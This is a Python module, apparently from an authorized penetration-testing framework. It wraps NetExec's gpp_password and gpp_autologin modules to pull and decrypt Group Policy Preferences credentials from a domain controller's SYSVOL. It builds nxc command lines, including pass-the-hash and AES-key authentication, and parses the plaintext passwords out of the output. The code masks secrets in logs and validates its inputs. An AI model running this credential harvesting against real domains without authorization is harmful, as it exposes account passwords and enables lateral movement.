"""Typed wrapper around NetExec's Group Policy Preferences credential modules: gpp_password and
gpp_autologin.

Group Policy Preferences could push local accounts to domain machines with a password stored in
an XML file in SYSVOL, encrypted with an AES key Microsoft published in the MS14-025 advisory.
Any authenticated user can read SYSVOL, so any authenticated user can read and decrypt those
passwords (MITRE ATT&CK T1552.006). gpp_password finds the cpassword in GPP XML and decrypts it;
gpp_autologin reads autologon credentials from registry.xml. Both are READ-ONLY on the directory
and change nothing, so this is classified auth_traverse, not intrusive — but what they return is
plaintext credentials, so the output is handled like the AS-REP/Kerberoast hashes: it leaves the
runner for the depot and never touches the evidence log.

Both are NetExec MODULES, invoked as `-M gpp_password` / `-M gpp_autologin` (not flags). Like the
other tool modules this is DATA: the request model is the allowlist, every field is explicit, and
the runner execs the argument vector with no shell. A held credential (any domain account) is
revealed at run time, masked in every logged command, and passed verbatim only to exec.
"""

from __future__ import annotations

import ast
import ipaddress
import re
from enum import Enum

from pydantic import BaseModel, ConfigDict, field_validator, model_validator
from .logins import sam

from ..policy.scope import ActionClass

# Reading and decrypting SYSVOL/registry GPP secrets is an authenticated read, not a state change.
ACTION_CLASS = ActionClass.auth_traverse

MAX_CREDS = 10000

_SAFE_ARG = re.compile(r"^[A-Za-z0-9_.,:/@=-]+$")  # structural args only, never the secret
_CONTROL = re.compile(r"[\x00-\x1f\x7f]")
_HEX = re.compile(r"^[0-9a-fA-F]+$")
_FQDN = re.compile(
    r"^(?=.{1,253}$)[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?"
    r"(\.[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?)*$"
)
_USERNAME = re.compile(r"^[^@\s\\/:*?\"<>|\x00-\x1f]{1,256}(@[A-Za-z0-9_.-]{1,253})?$")
_LOOT_ID = re.compile(r"^[A-Za-z0-9_-]{1,64}$")
_SAM = re.compile(r"^[A-Za-z0-9._-]{1,64}\$?$")  # the account name a found credential is for
_BLANK_LM = "aad3b435b51404eeaad3b435b51404ee"

# gpp_password prints one block per credential: a success line, then the decrypted password, then
# the other GPP attributes one per line (userName/accountName/runAs/username carry the account).
_FOUND = re.compile(r"Found credentials in\b")
_PW = re.compile(r"\bPassword:\s*(\S.*?)\s*$")
_USER = re.compile(r"\b(?:userName|accountName|runAs|username):\s*(\S.*?)\s*$", re.I)
# gpp_autologin prints Python list reprs of the values it read from registry.xml.
_LIST = {
    name: re.compile(name + r":\s*(\[.*\])")
    for name in ("Usernames", "Passwords", "Domains")
}


class Module(str, Enum):
    password = "gpp_password"
    autologin = "gpp_autologin"


class GppRequest(BaseModel):
    """A runnable GPP credential hunt: the DC to read SYSVOL from, the authenticating login, the
    one secret, and which module(s) to run."""

    model_config = ConfigDict(extra="forbid")

    domain: str
    username: str
    dc_ip: str  # the DC's address: the policy target. An IP, so egress can be checked.
    # exactly one secret
    password: str | None = None
    nt_hash: str | None = None
    lm_hash: str | None = None
    aes_key: str | None = None
    modules: list[Module] = [Module.password, Module.autologin]

    @field_validator("domain")
    @classmethod
    def _domain(cls, value: str) -> str:
        value = value.strip().rstrip(".").lower()
        if not _FQDN.match(value) or "." not in value:
            raise ValueError("domain must be a fully qualified AD domain, e.g. corp.example")
        return value

    @field_validator("username")
    @classmethod
    def _username(cls, value: str) -> str:
        value = value.strip()
        if not _USERNAME.match(value):
            raise ValueError("username: sAMAccountName or user@domain, no spaces or control characters")
        return value

    @field_validator("dc_ip")
    @classmethod
    def _dc_ip(cls, value: str) -> str:
        value = value.strip()
        try:
            ipaddress.ip_address(value)
        except ValueError:
            raise ValueError("dc_ip must be an IP address so egress can be checked")
        return value

    @field_validator("password")
    @classmethod
    def _password(cls, value: str | None) -> str | None:
        if value is None:
            return None
        if _CONTROL.search(value) or not value:
            raise ValueError("password must not be empty or contain control characters")
        return value

    @field_validator("nt_hash", "lm_hash")
    @classmethod
    def _nt(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) != 32 or not _HEX.match(value):
            raise ValueError("hash must be 32 hex characters (one half of an LM:NT pair)")
        return value

    @field_validator("aes_key")
    @classmethod
    def _aes(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) not in (32, 64) or not _HEX.match(value):
            raise ValueError("aes_key must be 32 (AES-128) or 64 (AES-256) hex characters")
        return value

    @field_validator("modules")
    @classmethod
    def _modules(cls, value: list[Module]) -> list[Module]:
        out: list[Module] = []
        for m in value:
            if m not in out:
                out.append(m)
        if not out:
            raise ValueError("choose at least one module: gpp_password, gpp_autologin")
        return out

    @model_validator(mode="after")
    def _one_secret(self) -> GppRequest:
        if sum([self.password is not None, self.nt_hash is not None, self.aes_key is not None]) != 1:
            raise ValueError("give exactly one of: password, nt_hash, aes_key")
        if self.lm_hash is not None and self.nt_hash is None:
            raise ValueError("lm_hash only pairs with nt_hash")
        return self

    def action_class(self) -> ActionClass:
        return ACTION_CLASS

    def _hashes(self) -> str:
        return f"{self.lm_hash or _BLANK_LM}:{self.nt_hash}"


class GppSpec(BaseModel):
    """The persistable part: everything but the secret. The plan stores this and names a depot
    item (credential_id); the engine reveals the secret at run time and calls to_request()."""

    model_config = ConfigDict(extra="forbid")

    domain: str
    username: str
    dc_ip: str
    credential_id: str
    modules: list[Module] = [Module.password, Module.autologin]

    _domain = field_validator("domain")(GppRequest._domain.__func__)
    _username = field_validator("username")(GppRequest._username.__func__)
    _dc_ip = field_validator("dc_ip")(GppRequest._dc_ip.__func__)
    _modules = field_validator("modules")(GppRequest._modules.__func__)

    @field_validator("credential_id")
    @classmethod
    def _credential(cls, value: str) -> str:
        value = value.strip()
        if not _LOOT_ID.match(value):
            raise ValueError("credential_id must be a depot loot id")
        return value

    def action_class(self) -> ActionClass:
        return ACTION_CLASS

    def to_request(self, **secret) -> GppRequest:
        return GppRequest(
            domain=self.domain, username=self.username, dc_ip=self.dc_ip,
            modules=list(self.modules), **secret,
        )


def build_argv(req: GppRequest, module: Module, *, mask: bool = False) -> list[str]:
    """The exact argument vector for one GPP module run. mask=True stars the secret. The runner
    runs this once per requested module (each module is a separate nxc invocation)."""
    stars = "********"
    argv = ["nxc", "smb", req.dc_ip, "-u", sam(req.username), "-d", req.domain]
    if req.password is not None:
        argv += ["-p", stars if mask else req.password]
    elif req.nt_hash is not None:
        argv += ["-H", stars if mask else req._hashes()]
    else:  # aes_key
        argv += ["--aesKey", stars if mask else req.aes_key]
    argv += ["-M", module.value]

    secret_values = {req.password, req.aes_key, req._hashes() if req.nt_hash else None, stars}
    for arg in argv:
        if arg in secret_values:
            continue
        if not _SAFE_ARG.match(arg):
            raise ValueError(f"refusing unsafe argument: {arg!r}")
    return argv


def render_command(req: GppRequest) -> str:
    """Command line(s) for the operator, with the secret masked — one line per requested module."""
    return "\n".join(" ".join(build_argv(req, m, mask=True)) for m in req.modules)


def _safe_list(literal: str) -> list[str]:
    """A Python list repr from module output -> a list of plain strings, safely. literal_eval
    only (never exec), then str() each element and bound the count."""
    try:
        value = ast.literal_eval(literal)
    except (ValueError, SyntaxError):
        return []
    if not isinstance(value, (list, tuple)):
        return []
    return [str(v) for v in value][:MAX_CREDS]


def parse_gpp_password(text: str) -> list[dict]:
    """Pull {account, password} pairs out of gpp_password output. Each credential is a block that
    begins at a 'Found credentials in' line, carries one 'Password: <decrypted>' line, and names
    its account in one of the GPP attribute lines. The password is kept verbatim (a found secret);
    the account is strictly filtered so a crafted XML cannot smuggle anything through."""
    out: list[dict] = []
    block: dict = {}

    def flush() -> None:
        if block.get("password"):
            out.append({"account": block.get("account", ""), "password": block["password"]})

    for line in text.splitlines():
        if _FOUND.search(line):
            flush()
            block = {}
            continue
        m = _PW.search(line)
        if m:
            block["password"] = m.group(1)
            continue
        mu = _USER.search(line)
        if mu and "account" not in block:
            cand = mu.group(1).strip()
            if _SAM.match(cand):
                block["account"] = cand
    flush()
    return out[:MAX_CREDS]


def parse_gpp_autologin(text: str) -> list[dict]:
    """Pull {account, password, realm} out of gpp_autologin output. The module prints list reprs
    of the usernames, domains and passwords it read from registry.xml; pair them positionally."""
    users: list[str] = []
    passwords: list[str] = []
    domains: list[str] = []
    for line in text.splitlines():
        if m := _LIST["Usernames"].search(line):
            users = _safe_list(m.group(1))
        elif m := _LIST["Passwords"].search(line):
            passwords = _safe_list(m.group(1))
        elif m := _LIST["Domains"].search(line):
            domains = _safe_list(m.group(1))
    out: list[dict] = []
    realm = domains[0].strip().lower() if domains else ""
    for i, password in enumerate(passwords):
        account = users[i].strip() if i < len(users) else ""
        if account and not _SAM.match(account):
            account = ""
        if password:
            out.append({"account": account, "password": password, "realm": realm})
    return out[:MAX_CREDS]
